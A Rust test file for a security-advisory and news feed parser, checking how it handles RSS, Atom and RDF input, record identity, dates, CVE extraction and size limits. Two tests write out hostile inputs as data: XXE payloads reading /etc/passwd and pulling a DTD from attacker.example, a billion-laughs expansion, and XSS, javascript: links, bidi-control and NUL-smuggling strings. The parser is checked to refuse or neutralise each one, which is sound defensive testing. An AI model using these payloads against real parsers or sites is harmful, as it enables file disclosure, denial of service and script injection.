//! RSS 2.0, Atom and RDF feeds.

pub mod common;

use common::{code, fixture, fixture_text, run, run_with};
use station_contracts::observation::{Advisory, ContentClass, News, Payload};
use station_parsers::Limits;

const ADVISORY: &str = "advisory discovery";
const NEWS: &str = "media discovery";

fn advisory(o: &station_contracts::observation::Observation) -> &Advisory {
    match &o.payload {
        Payload::Advisory(a) => a,
        _ => panic!("kind"),
    }
}

fn news(o: &station_contracts::observation::Observation) -> &News {
    match &o.payload {
        Payload::News(n) => n,
        _ => panic!("kind"),
    }
}

fn rss(items: &str) -> Vec<u8> {
    format!("<?xml version=\"1.0\"?><rss version=\"2.0\"><channel><title>t</title>{items}</channel></rss>").into_bytes()
}

#[test]
fn rss_happy_path_as_advisories() {
    let out = run("syndication", ADVISORY, &fixture("advisories.rss.xml")).unwrap();
    assert_eq!(out.len(), 3);
    let a = advisory(&out[0]);
    assert_eq!(a.advisory_id, "/node/24001");
    assert_eq!(
        a.title,
        "Example Agency Adds One Known Exploited Vulnerability to Catalog (CVE-2026-142748)"
    );
    assert_eq!(
        a.url.as_deref(),
        Some("https://advisories.example.gov/news-events/alerts/2026/12/09/adds-one")
    );
    assert_eq!(a.cves, vec!["CVE-2026-142748"]);
    assert_eq!(a.guidance, None);
    // The permitted summary, reduced to text (tags become spaces): the
    // anchor's href is gone.
    assert_eq!(
        a.excerpt.as_deref(),
        Some("Fixture body with a link . Patch now.")
    );
    assert_eq!(out[0].record_id, "/node/24001");
    assert_eq!(out[0].published_at.as_deref(), Some("2026-12-09T17:00:00Z"));
    assert_eq!(out[0].revision, "2026-12-09T17:00:00Z");

    // CDATA markup and the escaped ampersand are reduced to plain text.
    assert_eq!(
        advisory(&out[1]).title,
        "ICSA-26-343-01: Example PLC & HMI Vulnerabilities"
    );
    // A CVE named only in the summary is still an identifier of the item.
    assert_eq!(advisory(&out[1]).cves, vec!["CVE-2026-33001"]);

    // No guid: a hash of link, title and (absent) date is the identity. No
    // date: unknown, not invented.
    let key = "https://advisories.example.gov/news-events/alerts/undated\u{1f}Advisory without a guid or a date\u{1f}";
    assert_eq!(
        out[2].record_id,
        format!(
            "sha256:{}",
            station_parsers::canonical::sha256_hex(key.as_bytes())
        )
    );
    assert_eq!(out[2].published_at, None);
    assert_eq!(out[2].observed_at, None);
    assert_eq!(out[2].revision, "");
    assert_eq!(advisory(&out[2]).excerpt, None);

    // No markup attribute, enclosure or channel metadata leaks through.
    let all = serde_json::to_string(&out).unwrap();
    for absent in ["tracker.example", "file.pdf", "Fixture channel", "<"] {
        assert!(!all.contains(absent), "{absent}");
    }
}

#[test]
fn atom_happy_path() {
    let out = run("syndication", ADVISORY, &fixture("vulnotes.atom.xml")).unwrap();
    assert_eq!(out.len(), 2);
    let a = advisory(&out[0]);
    assert_eq!(a.advisory_id, "https://kb.example.org/vuls/id/123456");
    assert_eq!(
        a.url.as_deref(),
        Some("https://kb.example.org/vuls/id/123456")
    ); // rel=alternate, not rel=replies
    assert_eq!(out[0].published_at.as_deref(), Some("2026-12-08T14:00:00Z"));
    assert_eq!(out[0].revision, "2026-12-09T16:04:11Z"); // updated
    // The update time is the provider's latest observation of the entry.
    assert_eq!(out[0].observed_at.as_deref(), Some("2026-12-09T16:04:11Z"));
    let b = advisory(&out[1]);
    assert_eq!(
        b.title,
        "VU#654321: Example library CVE-2026-20001 and CVE-2026-20002"
    );
    assert_eq!(b.cves, vec!["CVE-2026-20001", "CVE-2026-20002"]);
    // Only `updated` present: it is not passed off as the publication time.
    assert_eq!(out[1].published_at, None);
    assert_eq!(out[1].observed_at.as_deref(), Some("2026-12-07T09:00:00Z"));
    // The Atom summary is kept as text; `content` is never read.
    assert_eq!(a.excerpt.as_deref(), Some("Overview Heap overflow."));
    assert!(!serde_json::to_string(&out).unwrap().contains("never read"));
}

#[test]
fn rdf_happy_path_and_international_text() {
    let out = run("syndication", ADVISORY, &fixture("alerts.rdf.xml")).unwrap();
    assert_eq!(out.len(), 2);
    assert_eq!(
        out[0].record_id,
        "https://www.cert.example.jp/english/at/2026/at260031.html"
    );
    assert_eq!(out[0].published_at.as_deref(), Some("2026-12-09T06:00:00Z"));
    let b = advisory(&out[1]);
    assert!(b.title.ends_with("— 注意喚起"));
    assert_eq!(b.cves, vec!["CVE-2026-33333"]);
}

#[test]
fn an_updated_rdf_item_stays_one_record_keyed_on_its_resource() {
    // JPCERT retitles an alert "[Updated]" and keeps its dc:date and
    // rdf:about (at260036.html, 1 December 2026): the same record, a new
    // digest, never a second advisory.
    let text = fixture_text("alerts.rdf.xml");
    let before = run("syndication", ADVISORY, text.as_bytes()).unwrap();
    let updated = text.replacen(
        "<title>Security Alert: Example Vendor",
        "<title>Security Alert: [Updated] Example Vendor",
        1,
    );
    let after = run("syndication", ADVISORY, updated.as_bytes()).unwrap();
    assert_eq!(after[0].record_id, before[0].record_id);
    assert_eq!(
        after[0].record_id,
        "https://www.cert.example.jp/english/at/2026/at260031.html"
    );
    assert_eq!(after[0].revision, before[0].revision);
    assert_ne!(after[0].digest, before[0].digest);
}

#[test]
fn the_wordpress_footer_is_not_part_of_a_summary() {
    // As CyberScoop's feed of 11 December 2026 ends every description.
    let item = |description: &str| {
        let out = run(
            "syndication",
            NEWS,
            &rss(&format!(
                "<item><guid>c1</guid><title>Nominees pass committee</title>\
                 <description><![CDATA[{description}]]></description></item>"
            )),
        )
        .unwrap();
        news(&out[0]).excerpt.clone()
    };
    assert_eq!(
        item(
            "<p>The committee approved both nominees.</p>\n<p>The post \
             <a href=\"https://cyberscoop.com/x/\">National Cyber Director, CISA nominees \
             pass Senate committee</a> appeared first on \
             <a href=\"https://cyberscoop.com\">CyberScoop</a>.</p>\n"
        )
        .as_deref(),
        Some("The committee approved both nominees.")
    );
    // A summary that only mentions a post keeps its words.
    assert_eq!(
        item("The post office reopened. It appeared first on Monday").as_deref(),
        Some("The post office reopened. It appeared first on Monday")
    );
    // A summary that is nothing but the footer has no excerpt.
    assert_eq!(
        item("<p>The post <a href=\"https://x.example/\">T</a> appeared first on X.</p>"),
        None
    );
}

#[test]
fn role_selects_news_or_advisory_and_other_roles_are_refused() {
    let out = run("syndication", NEWS, &fixture("advisories.rss.xml")).unwrap();
    let n = news(&out[0]);
    assert_eq!(n.native_id, "/node/24001");
    assert_eq!(n.cves, vec!["CVE-2026-142748"]);
    assert_eq!(n.content_class, ContentClass::Unknown);
    assert_eq!(
        n.excerpt.as_deref(),
        Some("Fixture body with a link . Patch now.")
    );
    assert_eq!(out[0].payload.kind(), "news");
    assert_eq!(news(&out[1]).cves, vec!["CVE-2026-33001"]);
    for role in ["service impact", "", "Advisory Discovery"] {
        assert_eq!(
            code(run("syndication", role, &fixture("advisories.rss.xml"))),
            "unsupported_role",
            "{role:?}"
        );
    }
}

#[test]
fn malformed_feeds_are_rejected() {
    for bad in [
        &b"<rss><channel><item><title>unterminated"[..],
        b"",
        b"not xml at all",
        b"<html><body>Access denied</body></html>",
        b"<rss version=\"2.0\"></rss>",
        b"<feed><entry><id>x</id><title>no atom namespace</title></entry></feed>",
        b"{\"items\":[]}",
        &[0xff, 0xfe, b'<', 0, b'r', 0],
    ] {
        assert_eq!(
            code(run("syndication", NEWS, bad)),
            "malformed",
            "{:?}",
            String::from_utf8_lossy(bad)
        );
    }
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><title>no identity</title></item>")
        )),
        "invalid_field"
    );
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><guid>g1</guid><title> \t </title></item>")
        )),
        "invalid_field"
    );
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><guid>g1</guid><description>d</description></item>")
        )),
        "invalid_field"
    );
    // An empty feed is valid and yields nothing.
    assert_eq!(run("syndication", NEWS, &rss("")).unwrap().len(), 0);
}

#[test]
fn dtds_and_entities_are_never_processed() {
    let xxe = b"<?xml version=\"1.0\"?><!DOCTYPE rss [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><rss version=\"2.0\"><channel><item><guid>1</guid><title>&xxe;</title></item></channel></rss>";
    assert_eq!(code(run("syndication", NEWS, xxe)), "dtd_refused");
    let laughs = b"<?xml version=\"1.0\"?><!DOCTYPE rss [<!ENTITY a \"ha\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;\"><!ENTITY c \"&b;&b;&b;&b;&b;&b;&b;&b;\">]><rss version=\"2.0\"><channel><item><guid>1</guid><title>&c;</title></item></channel></rss>";
    assert_eq!(code(run("syndication", NEWS, laughs)), "dtd_refused");
    let parameter = b"<?xml version=\"1.0\"?><!DOCTYPE rss [<!ENTITY % ext SYSTEM \"https://attacker.example/x.dtd\"> %ext;]><rss version=\"2.0\"><channel/></rss>";
    assert_eq!(code(run("syndication", NEWS, parameter)), "dtd_refused");
    // An undeclared entity is an error, not an empty string.
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><guid>1</guid><title>&undeclared;</title></item>")
        )),
        "malformed"
    );
}

#[test]
fn depth_node_and_item_caps() {
    let deep = format!(
        "<rss version=\"2.0\"><channel>{}{}</channel></rss>",
        "<a>".repeat(40),
        "</a>".repeat(40)
    );
    assert_eq!(code(run("syndication", NEWS, deep.as_bytes())), "too_deep");
    // Far past any sane depth: must fail cleanly rather than exhaust the stack.
    let very_deep = format!(
        "<rss version=\"2.0\"><channel>{}{}</channel></rss>",
        "<a>".repeat(200_000),
        "</a>".repeat(200_000)
    );
    assert_eq!(
        code(run("syndication", NEWS, very_deep.as_bytes())),
        "too_deep"
    );

    use std::fmt::Write as _;
    let mut items = String::new();
    for i in 0..50 {
        write!(
            items,
            "<item><guid>g{i}</guid><title>Item {i}</title></item>"
        )
        .unwrap();
    }
    // Over the cap: the newest (first) items are kept, the rest ignored.
    let limits = Limits {
        feed_max_items: 49,
        ..Limits::default()
    };
    let kept = run_with("syndication", NEWS, &rss(&items), &limits).unwrap();
    assert_eq!(kept.len(), 49);
    assert!(kept.iter().all(|o| o.record_id != "g49"));
    let limits = Limits {
        feed_max_items: 50,
        ..Limits::default()
    };
    assert_eq!(
        run_with("syndication", NEWS, &rss(&items), &limits)
            .unwrap()
            .len(),
        50
    );
    let limits = Limits {
        xml_max_nodes: 100,
        ..Limits::default()
    };
    assert_eq!(
        code(run_with("syndication", NEWS, &rss(&items), &limits)),
        "too_large"
    );
    let limits = Limits {
        small_body_max_bytes: 100,
        ..Limits::default()
    };
    assert_eq!(
        code(run_with("syndication", NEWS, &rss(&items), &limits)),
        "too_large"
    );
}

#[test]
fn duplicate_entries_collapse_to_one_record() {
    let body = rss(
        "<item><guid>same</guid><title>First</title></item><item><guid>same</guid><title>Second copy</title></item><item><guid>other</guid><title>Third</title></item>",
    );
    let out = run("syndication", NEWS, &body).unwrap();
    assert_eq!(out.len(), 2);
    assert_eq!(news(&out[0]).title, "First");
    assert_eq!(news(&out[1]).native_id, "other");
}

#[test]
fn hostile_strings_are_neutralised() {
    let long_title = "Breaking ".repeat(2000);
    let long_guid = format!("https://news.example/{}", "p".repeat(5000));
    let body = rss(&format!(
        "<item><guid>h1</guid><title>&#x202E;evil&#x2066; &lt;script&gt;alert(1)&lt;/script&gt; &lt;img src=x onerror=alert(2)&gt; ok&#x9;&#xA;done&#x200F;</title><link>javascript:alert(1)</link><pubDate>Wed, 09 Dec 2026 12:00:00 +0000; DROP TABLE</pubDate></item>\
         <item><guid>h2</guid><title><![CDATA[<b onclick=\"x\">Bold</b> &amp;lt;iframe src=//evil&amp;gt; CVE-2026-0001<!-- c -->]]></title><link>https://news.example/a b</link></item>\
         <item><guid>h3</guid><title>{long_title}</title><link> https://news.example/ok?x=1&amp;y=2 </link></item>\
         <item><guid>{long_guid}</guid><title>Long guid</title></item>\
         <item><guid>h5</guid><title>Fix CVE-2026-1111 CVE-2026-1111 cve-2026-2222 CVE-2026-33 CVE-99999-4444 xCVE-2026-5555</title></item>"
    ));
    let out = run("syndication", NEWS, &body).unwrap();
    assert_eq!(out.len(), 5);

    let a = news(&out[0]);
    assert_eq!(a.title, "evil alert(1) ok done");
    assert_eq!(a.url, None); // javascript: is not a link
    assert_eq!(out[0].published_at, None); // trailing junk makes the date unknown

    let b = news(&out[1]);
    assert_eq!(b.title, "Bold CVE-2026-0001");
    assert_eq!(b.cves, vec!["CVE-2026-0001"]);
    assert_eq!(b.url, None); // whitespace inside a URL

    let c = news(&out[2]);
    assert!(c.title.len() <= 300 && c.title.starts_with("Breaking Breaking"));
    assert_eq!(c.url.as_deref(), Some("https://news.example/ok?x=1&y=2"));

    let d = news(&out[3]);
    assert!(d.native_id.starts_with("sha256:") && d.native_id.len() == 71);
    assert_eq!(out[3].record_id, d.native_id);

    assert_eq!(news(&out[4]).cves, vec!["CVE-2026-1111"]);

    let all = serde_json::to_string(&out).unwrap();
    assert!(!all.contains('<') && !all.contains("onerror") && !all.contains("iframe"));

    // A NUL cannot be smuggled in as a character reference or a raw byte.
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><guid>n</guid><title>a&#0;b</title></item>")
        )),
        "malformed"
    );
    assert_eq!(
        code(run(
            "syndication",
            NEWS,
            &rss("<item><guid>n</guid><title>a\u{0}b</title></item>")
        )),
        "nul_byte"
    );
}

#[test]
fn fixtures_are_small_and_synthetic() {
    for name in ["advisories.rss.xml", "vulnotes.atom.xml", "alerts.rdf.xml"] {
        assert!(fixture_text(name).len() < 4096, "{name}");
    }
}
